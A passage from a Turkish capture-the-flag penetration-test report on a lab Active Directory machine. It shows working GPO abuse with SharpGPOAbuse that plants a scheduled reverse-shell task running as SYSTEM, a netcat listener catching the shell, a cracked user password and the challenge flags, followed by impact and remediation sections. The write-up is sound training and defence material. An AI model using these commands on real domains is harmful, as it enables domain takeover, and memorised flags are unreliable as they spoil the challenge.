New-GPLink -Name "BurakRev" -Target "DC=frizz,DC=htb"
```
```text
GpoId       : 1de88604-eba9-45a3-9475-f42478fdc7a9
DisplayName : BurakRev
Enabled     : True
Enforced    : False
Target      : DC=frizz,DC=htb
Order       : 2
```

```powershell
\windows\temp\SharpGPOAbuse.exe --addcomputertask --GPOName "BurakRev" --Author "burak" --TaskName "RevShell" --Command "cmd.exe" --Arguments "/c powershell -ExecutionPolicy Bypass -File C:\Windows\Temp\rev.ps1"
```
```text
[+] Domain = frizz.htb
[+] Domain Controller = frizzdc.frizz.htb
[+] Distinguished Name = CN=Policies,CN=System,DC=frizz,DC=htb
[+] GUID of "BurakRev" is: {1DE88604-EBA9-45A3-9475-F42478FDC7A9}
[+] Creating file \\frizz.htb\SysVol\frizz.htb\Policies\{1DE88604-EBA9-45A3-9475-F42478FDC7A9}\Machine\Preferences\ScheduledTasks\ScheduledTasks.xml
[+] versionNumber attribute changed successfully
[+] The version number in GPT.ini was increased successfully.
[+] The GPO was modified to include a new immediate task. Wait for the GPO refresh cycle.
[+] Done!
```

**Etki:** Bu sefer GPO GUID'i başarıyla çözümlendi ve görev eklendi — `cmd.exe /c powershell ... -File C:\Windows\Temp\rev.ps1` komutu, GPO ile DC üzerinde SYSTEM bağlamında çalışacak bir zamanlanmış görev olarak kaydedildi.

**GPO'nun uygulanmasının zorlanması:**

```powershell
gpupdate /force
```
```text
Updating policy...

Computer Policy update has completed successfully.
User Policy update has completed successfully.
```

---

### 4.12 Root Flag — GPO Üzerinden Tetiklenen Reverse Shell ile SYSTEM

```bash
rlwrap nc -lvnp 4444
```
```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.148.49] 50051
SHELL> whoami
nt authority\system
```

**Etki:** GPO üzerinden enjekte edilen scheduled task, DC'nin yerel SYSTEM bağlamında çalışarak tam bir ters bağlantı sağladı.

```text
SHELL> pwd
```
```text
Path               
----               
C:\Windows\system32
```

```text
SHELL> cd ../..
SHELL> dir
```
```text
    Directory: C:\

Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----         3/10/2025   3:39 PM                inetpub                                                              
d-----          5/8/2021   1:15 AM                PerfLogs                                                             
d-r---         7/24/2025  12:41 PM                Program Files                                                        
d-----          5/8/2021   2:34 AM                Program Files (x86)                                                  
d-r---        10/29/2024   7:31 AM                Users                                                                
d-----         3/10/2025   3:41 PM                Windows                                                              
d-----        10/29/2024   7:28 AM                xampp                                                                
```

```text
SHELL> cd Users
SHELL> dir
```
```text
    Directory: C:\Users

Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----         3/11/2025   3:37 PM                Administrator                                                        
d-----        12/12/2026   1:13 PM                f.frizzle                                                            
d-----        12/12/2026   1:29 PM                M.SchoolBus                                                          
d-r---        10/29/2024   7:13 AM                Public                                                               
d-----         2/19/2025   1:35 PM                v.frizzle                                                            
d-----         2/19/2025   1:35 PM                w.Webservice                                                         
```

```text
SHELL> cd Administrator
SHELL> dir
```
```text
    Directory: C:\Users\Administrator

Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-r---        10/29/2024   7:13 AM                3D Objects                                                           
d-r---        10/29/2024   7:13 AM                Contacts                                                            
d-r---         2/26/2025   1:53 PM                Desktop                                                             
d-r---         2/26/2025   8:13 AM                Documents                                                            
d-r---        10/29/2024   7:13 AM                Downloads                                                            
d-r---        10/29/2024   7:13 AM                Favorites                                                            
d-r---        10/29/2024   7:13 AM                Links                                                                
d-r---        10/29/2024   7:13 AM                Music                                                                
d-r---        10/29/2024   7:13 AM                Pictures                                                             
d-r---        10/29/2024   7:13 AM                Saved Games                                                          
d-r---        10/29/2024   7:13 AM                Searches                                                             
d-r---        10/29/2024   7:13 AM                Videos                                                               
```

```text
SHELL> cd Desktop
SHELL> dir
```
```text
    Directory: C:\Users\Administrator\Desktop

Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         2/25/2025   2:06 PM           2083 cleanup.ps1                                                          
-ar---        12/12/2026  12:19 PM             34 root.txt                                                             
```

```text
SHELL> type root.txt
```
```text
f012c9318921b53090257e27815b9633
```

**Root Flag:** `f012c9318921b53090257e27815b9633`

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Gibbon-LMS footer'ında versiyon sızıntısı | CVE-2023-45878'in doğrudan hedeflenebilmesi |
| 2 | CVE-2023-45878 (kimlik doğrulamasız dosya yükleme/RCE) | `frizz\w.webservice` bağlamında tam reverse shell |
| 3 | `config.php`'de açık metin DB kimlik bilgileri | Gibbon veritabanına erişim ve `f.frizzle` hash'inin çekilmesi |
| 4 | Zayıf parola (`Jenni_Luvs_Magic23`) | `f.frizzle` hesabının ele geçirilmesi (User Flag) |
| 5 | Recycle Bin'de temizlenmemiş WAPT yedeği | `wapt-backup-sunday.7z` içinden base64 kodlu parolanın sızdırılması |
| 6 | Parola tekrar kullanımı (`m.schoolbus`) | İkinci bir domain kullanıcısının ele geçirilmesi |
| 7 | `m.schoolbus ∈ Group Policy Creator Owners` | Domain köküne bağlanabilen bir GPO oluşturma yetkisi |
| 8 | SharpGPOAbuse ile scheduled task enjeksiyonu | GPO'nun DC üzerinde SYSTEM bağlamında çalıştırılması (Root Flag) |

**Genel Sonuç:** Zincirin tamamı, **eski/yamasız bir üçüncü parti web uygulaması (Gibbon-LMS), config dosyasında saklanan açık metin kimlik bilgileri, temizlenmemiş bir yedek dosyasındaki zayıf şekilde gizlenmiş (base64) parola ve aşırı geniş bir Group Policy yetkisinin** birleşiminden oluşuyor; hiçbir bellek bozulması tabanlı exploit kullanılmadı.

---

## 6. Remediation / Mitigation Önerileri

1. **Üçüncü Parti Web Uygulaması Yama Yönetimi:** Gibbon-LMS gibi üçüncü parti uygulamalar güncel tutulmalı; `CVE-2023-45878` için yayınlanan resmi yama derhal uygulanmalı. Uygulama versiyon bilgisi footer gibi herkese açık alanlarda gösterilmemeli.
2. **Dosya Yükleme Doğrulaması:** Uygulama seviyesinde dosya yükleme uç noktaları, dosya içeriğini (magic bytes) ve uzantısını sıkı şekilde doğrulamalı; `img` gibi parametrelerin keyfi dosya yoluna ve içeriğine izin vermesi engellenmeli.
3. **Config Dosyalarında Kimlik Bilgisi Saklama:** `config.php` gibi dosyalarda veritabanı parolaları açık metin tutulmamalı; ortam değişkenleri, bir secrets manager (HashiCorp Vault, Azure Key Vault vb.) veya en azından şifrelenmiş config kullanılmalı.
4. **Parola Politikası:** Kullanıcı parolaları (`Jenni_Luvs_Magic23` gibi) rockyou.txt tabanlı sözlük saldırılarına karşı dayanıksız; minimum karmaşıklık ve uzunluk politikaları zorunlu kılınmalı, MFA değerlendirilmelidir.
5. **Geçici/Yedek Dosyaların Temizlenmesi:** `%TEMP%` dizinine bırakılan yedek dosyaları (WAPT backup gibi) silinse bile Recycle Bin'de kalabiliyor; hassas yedekler işlem bitiminde `Remove-Item -Force` ile kalıcı olarak silinmeli, Recycle Bin düzenli temizlenmeli.
6. **Yapılandırma Dosyalarında Encoding ≠ Şifreleme:** `wapt_password` gibi değerler yalnızca base64 ile "gizlenmiş", bu şifreleme değildir. Hassas config değerleri gerçek şifreleme (ör. DPAPI, AES ile ve anahtar yönetimiyle) kullanılarak saklanmalı.
7. **Parola Tekrar Kullanımının Önlenmesi:** Servis/uygulama parolalarının (WAPT gibi) domain kullanıcı parolalarıyla aynı olması önlenmeli; her sistem için benzersiz, merkezi bir parola yöneticisinden (kurumsal, kullanıcı erişimi dışında) türetilen parolalar kullanılmalı.
8. **`Group Policy Creator Owners` Üyeliğinin Kısıtlanması:** Bu grup yalnızca GPO yönetiminden sorumlu, güvenilir Tier-0/Tier-1 yöneticilerine ait olmalı; `m.schoolbus` gibi sıradan bir kullanıcı hesabının bu grupta bulunması kritik bir yanlış yapılandırmadır ve derhal düzeltilmelidir.
9. **GPO Oluşturma ve Bağlama Yetkilerinin Ayrıştırılması:** GPO oluşturma yetkisi olan kullanıcıların otomatik olarak domain köküne veya hassas OU'lara bağlama (link) yetkisine sahip olmaması sağlanmalı; bu iki yetki ayrı prensiplere delege edilmeli.
10. **GPO Değişikliklerinin İzlenmesi:** Yeni GPO oluşturma, GPO linkleme ve `ScheduledTasks.xml` gibi GPP (Group Policy Preferences) dosyalarındaki değişiklikler SIEM/EDR üzerinden izlenmeli; bu tür değişiklikler genellikle saldırganların domain genelinde kod çalıştırmak için kullandığı bir yöntemdir.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `feroxbuster`, `curl`, `CVE-2023-45878` PoC (davidzzo23), `rlwrap`/`nc`, `mysql.exe`, `hashcat`, `ntpdate`, `nxc (NetExec)`, `kinit`/`klist` (MIT Kerberos), `impacket-getTGT`, `ssh` (GSSAPI/Kerberos), PowerShell (`Format-Hex`, `BitConverter`, `Shell.Application` COM), `7z`, `base64`, `Get-ADDomain`/`Get-GPO`/`Get-ADGroupMember`/`Get-GPPermission` (ActiveDirectory & GroupPolicy modülleri), `SharpGPOAbuse.exe`

### B. Saldırı Zinciri Özeti

| Kaynak | Yöntem/Yetki | Hedef |
|---|---|---|
| (unauthenticated) | CVE-2023-45878 | w.webservice (RCE) |
| w.webservice | config.php okuma | MrGibbonsDB (MySQL) |
| MrGibbonsDB | gibbonperson tablosu | f.frizzle (hash) |
| f.frizzle (hashcat) | Kerberos/SSH | User Flag |
| f.frizzle | Recycle Bin forensics | wapt-backup-sunday.7z |
| wapt_password (base64) | credential reuse | m.schoolbus |
| m.schoolbus | MemberOf | Group Policy Creator Owners |
| m.schoolbus | New-GPO + New-GPLink + SharpGPOAbuse | NT AUTHORITY\SYSTEM |

### C. Flags

**User Flag:** `cb53810d5ed5fa4e54f02867cab6b43e`
**Root Flag:** `f012c9318921b53090257e27815b9633`
